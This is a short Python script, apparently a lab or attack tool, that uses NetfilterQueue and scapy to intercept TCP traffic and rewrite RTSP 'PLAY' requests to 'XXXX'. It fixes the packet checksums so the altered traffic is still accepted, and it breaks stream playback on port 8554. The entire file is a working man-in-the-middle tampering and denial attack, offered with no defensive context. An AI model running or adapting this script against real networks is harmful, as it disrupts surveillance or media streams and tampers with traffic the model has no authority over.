from netfilterqueue import NetfilterQueue
from scapy.all import IP, TCP, Raw

def procesar(pkt):
    scapy_pkt = IP(pkt.get_payload())
    if scapy_pkt.haslayer(TCP) and scapy_pkt.haslayer(Raw):
        payload = scapy_pkt[Raw].load
        if b"PLAY rtsp://" in payload:
            print("[!] Interceptado PLAY -> reemplazando por XXXX")
            scapy_pkt[Raw].load = payload.replace(b"PLAY rtsp://", b"XXXX rtsp://", 1)
            del scapy_pkt[IP].len
            del scapy_pkt[IP].chksum
            del scapy_pkt[TCP].chksum
            pkt.set_payload(bytes(scapy_pkt))
    pkt.accept()

nfq = NetfilterQueue()
nfq.bind(1, procesar)
print("Esperando comando PLAY en TCP 8554... (Ctrl+C para salir)")
try:
    nfq.run()
except KeyboardInterrupt:
    nfq.unbind()
